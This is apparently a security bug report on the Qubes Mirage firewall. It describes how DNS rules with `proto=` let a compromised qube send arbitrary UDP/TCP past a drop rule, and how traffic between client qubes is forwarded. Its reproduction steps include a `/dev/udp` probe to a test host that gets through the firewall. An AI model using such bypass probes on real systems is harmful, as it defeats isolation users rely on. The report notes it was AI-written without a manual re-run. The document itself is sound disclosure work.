1. A compromised client qube can send UDP to any address and port when its user limited it to DNS with `accept specialtarget=dns proto=udp` followed by `drop`. With `proto=tcp`, it can send TCP the same way. Either way it gets past the firewall policy set in dom0 with `qvm-firewall`. I tested this on bare-metal Qubes OS 4.3.2. On current main (`80bdb884`), the firewall forwarded UDP to 198.51.100.7:9999 and 198.51.100.7:53, past the drop rule. It also forwarded TCP SYNs to 198.51.100.7:80.  The default rules have no DNS rule with `proto=`, so only users who add such a rule are affected.

   ```
   # dom0
   qvm-firewall <client> reset
   qvm-firewall <client> del --rule-no 0
   qvm-firewall <client> add accept specialtarget=dns proto=udp
   qvm-firewall <client> add drop
   # net qube
   sudo tcpdump -nn -i <vif of the mirage firewall> udp port 9999
   # client qube
   echo test > /dev/udp/198.51.100.7/9999
   ```

   My run sent the same UDP packet with a small Python probe instead of bash.

   
   

   the cause is in `matches_proto`. A rule with `proto=` checks only the protocol and ports and never looks at `specialtarget`: https://github.com/mirage/qubes-mirage-firewall/blob/80bdb88499771ed74fbeae001f24b58643a2acbb/rules.ml#L36-L41

   Until there is a fix, use `accept specialtarget=dns` without `proto=`. 

   #243 fixes this point. I tested it on the same machine and posted the result there. With #243, only DNS to the Qubes DNS addresses on port 53 leaves the firewall, for both `proto=udp` and `proto=tcp`. 

2. Traffic from one client qube to another client qube behind the same Mirage firewall is checked only against the sending qube's rules. With the default `accept` rule, it is forwarded. The Linux sys-firewall behaves differently. The Qubes docs say "Normally any networking traffic between qubes is prohibited for security reasons" (https://doc.qubes-os.org/en/latest/user/security-in-qubes/firewall.html#enabling-networking-between-two-qubes). In #243, palainp wrote that this traffic should probably be denied unless the user adds a rule for it. He also wrote that it needs a separate PR, because it changes behaviour for users. I didn't test it.

Proof page with the results table and all raw logs: https://github.com/faycalbaklouti/qubes-os-security-lab/blob/538c83c044c5158cf0adcac72f94a49eb42a9aa5/proofs/mirage__qubes-mirage-firewall__243-244/243.md

[collapsed: Decisive lines (net qube capture on the firewall's vif, client probe results)]

Written with AI assistance: AI models found the bug, ran the tests on Qubes OS 4.3.2 and wrote this text, without a manual re-run.
